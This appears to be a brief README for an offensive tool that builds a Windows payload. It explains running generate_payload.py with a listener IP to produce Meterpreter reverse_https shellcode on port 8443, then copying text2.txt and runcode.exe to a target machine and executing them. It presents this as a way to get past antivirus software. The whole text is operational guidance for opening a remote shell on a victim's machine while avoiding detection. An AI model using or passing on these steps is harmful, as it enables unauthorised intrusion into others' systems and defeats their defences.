This is not something that i have tested very extensively, but it seems to work and is very convenient.

Take the Python script (generate_payload.py) and run it on Kali linux 2 by specifying the IP address on which your listener is running on.The python script takes as input textgen.cs to generate text2.txt. Copy text2.txt and runcode.exe to the target machine and execute runcode.exe. 

`python generate_payload.py 10.1.1.2`

The script defaults to generate the msf shellcode for (windows/x64/meterpreter/reverse_https) on the port 8443. You can try and modify the script to use the payload of your choice.

This method gets past more AVs than when the shellcode is simply copied to the Csharp script and built into an exe.